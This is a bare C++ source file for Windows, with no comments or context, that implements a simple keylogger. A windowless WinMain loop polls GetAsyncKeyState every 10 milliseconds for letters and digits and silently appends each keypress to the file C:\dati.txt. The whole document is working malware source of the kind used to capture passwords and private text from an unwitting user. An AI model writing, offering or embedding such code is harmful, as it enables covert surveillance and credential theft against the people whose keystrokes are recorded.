

#include <cstdint>
#include <windows.h> 
#include <fstream>


const char charachters[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890";
constexpr uint8_t sizeofcharachters = (sizeof(charachters)) - 1;//  /0

void Write(char letter)
{
    std::ofstream fileTxt(R"(C:\dati.txt)", std::ios::app);
    fileTxt << letter;
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow)
{

    while (true)
    {
        for (uint8_t i = 0; i < sizeofcharachters; i++)
        {
            char character = charachters[i];
            if (GetAsyncKeyState(character) & 0x0001)
            {
                Write(character);
            }
        }
        Sleep(10);
    }
}

